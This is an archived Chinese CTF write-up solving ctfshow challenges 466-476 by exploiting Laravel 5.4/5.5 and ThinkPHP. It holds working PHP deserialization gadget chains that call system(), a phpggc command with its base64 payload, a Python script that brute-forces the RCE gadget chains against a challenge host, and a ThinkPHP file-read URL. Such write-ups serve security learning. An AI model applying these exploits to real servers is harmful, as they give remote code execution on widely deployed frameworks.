---
title: ctfshow框架复现
author: 伊卡洛维奇
blog_name: Ikalovic@Hexo
blog_url: https://lunereal.1kal0vic.top/
source_url: https://lunereal.1kal0vic.top/2025/09/25/ctfshow%E6%A1%86%E6%9E%B6%E5%A4%8D%E7%8E%B0
published_at: '2025-09-25'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- -web
summary: 'web466Laravel5.4版本,查看网上找到poc: 1234567891011121314151617181920212223242526272829303132<?php/* * @Author: Ikalovic
  2298268003@qq.com * @Date: 2025-09-25 23:19:08...'
license: 版权归原作者所有
content_hash: sha256:000c37b01681bd23fe7a2e2ff8f6e2a67acf02ec3d55c76e87e2355d328b8e3d
---

> **原文标题**：ctfshow框架复现
> **作者 / 博客**：伊卡洛维奇（[Ikalovic@Hexo](https://lunereal.1kal0vic.top/)）
> **原文链接**：<https://lunereal.1kal0vic.top/2025/09/25/ctfshow%E6%A1%86%E6%9E%B6%E5%A4%8D%E7%8E%B0>
> **发布日期**：2025-09-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# web466

Laravel5.4版本,查看网上找到poc:

```
<?php
/*
 * @Author: Ikalovic 2298268003@qq.com
 * @Date: 2025-09-25 23:19:08
 * @LastEditors: Ikalovic 2298268003@qq.com
 * @LastEditTime: 2025-09-25 23:22:16
 * @FilePath: \undefinede:\CTF\ctf\web\知识积累\网站框架漏洞积累\Laravel5.4\poc2.php
 * @Description: 这是默认设置,请设置`customMade`, 打开koroFileHeader查看配置 进行设置: https://github.com/OBKoro1/koro1FileHeader/wiki/%E9%85%8D%E7%BD%AE
 */
namespace Illuminate\Validation {
    class Validator {
       public $extensions = [];
       public function __construct() {
            $this->extensions = ['' => 'system'];
       }
    }
}

namespace Illuminate\Broadcasting {
    use  Illuminate\Validation\Validator;
    class PendingBroadcast {
        protected $events;
        protected $event;
        public function __construct($cmd)
        {
            $this->events = new Validator();
            $this->event = $cmd;
        }
    }
    echo base64_encode(serialize(new PendingBroadcast('cat /flag')));
}
?>
```

使用方法：/admin/序列化串base64

cat /flag得到flag

# web467

Laravel5.5版本

用网上链条:

```
<?php
namespace Illuminate\Broadcasting
{
    use  Illuminate\Events\Dispatcher;
    class PendingBroadcast
    {
        protected $events;
        protected $event;
        public function __construct($cmd)
        {
            $this->events = new Dispatcher($cmd);
            $this->event=$cmd;
        }
    }
    echo base64_encode(serialize(new PendingBroadcast("cat /flag")));
}

namespace Illuminate\Events
{
    class Dispatcher
    {
        protected $listeners;
        public function __construct($event){
            $this->listeners=[$event=>['system']];
        }
    }
}
```

# web468

Laravel5.5版本

使用工具phpggc,poc:`./phpggc Laravel/RCE3 system "cat /f* >1.txt"|base64`

得到exp:

````
Tzo0MDoiSWxsdW1pbmF0ZVxCcm9hZGNhc3RpbmdcUGVuZGluZ0Jyb2FkY2FzdCI6MTp7czo5OiIA
KgBldmVudHMiO086Mzk6IklsbHVtaW5hdGVcTm90aWZpY2F0aW9uc1xDaGFubmVsTWFuYWdlciI6
Mzp7czo2OiIAKgBhcHAiO3M6MTQ6ImNhdCAvZiogPjEudHh0IjtzOjE3OiIAKgBkZWZhdWx0Q2hh
bm5lbCI7czoxOiJ4IjtzOjE3OiIAKgBjdXN0b21DcmVhdG9ycyI7YToxOntzOjE6IngiO3M6Njoi
c3lzdGVtIjt9fX0K
```
````

# Web469-472

均可以用phpggc速通，写个py脚本遍历rce payload：

```
import os
import requests

for i in range(1,20):
    data=os.popen(f"./phpggc  Laravel/RCE{i} system 'cat /f* >1.txt'|base64").read()
    url = f"https://36c90604-17a4-483d-b420-c4a064444212.challenge.ctf.show/admin/{data}"
    requests.get(url)
    res = requests.get("https://36c90604-17a4-483d-b420-c4a064444212.challenge.ctf.show/1.txt").text
    if 'ctfshow' in res:
    	 print(res)
         print(f"RCE{i}success!")
```

# web473

使用工具一把梭

payload：

```
https://6a7b4eda-5fa4-48c5-9991-7dfe90e70c8c.challenge.ctf.show?s=index/\think\Lang/load&file=/flag
```

# web474-476

Thinkphp框架判断：访问`http://xxx:8080/router.php`，Thinkphp里面必定含有这个php文件。再次访问`http://xxx:8080/?s=a`

poc网址：`https://blog.csdn.net/qq_67473072/article/details/131696323`

推荐一把梭解决
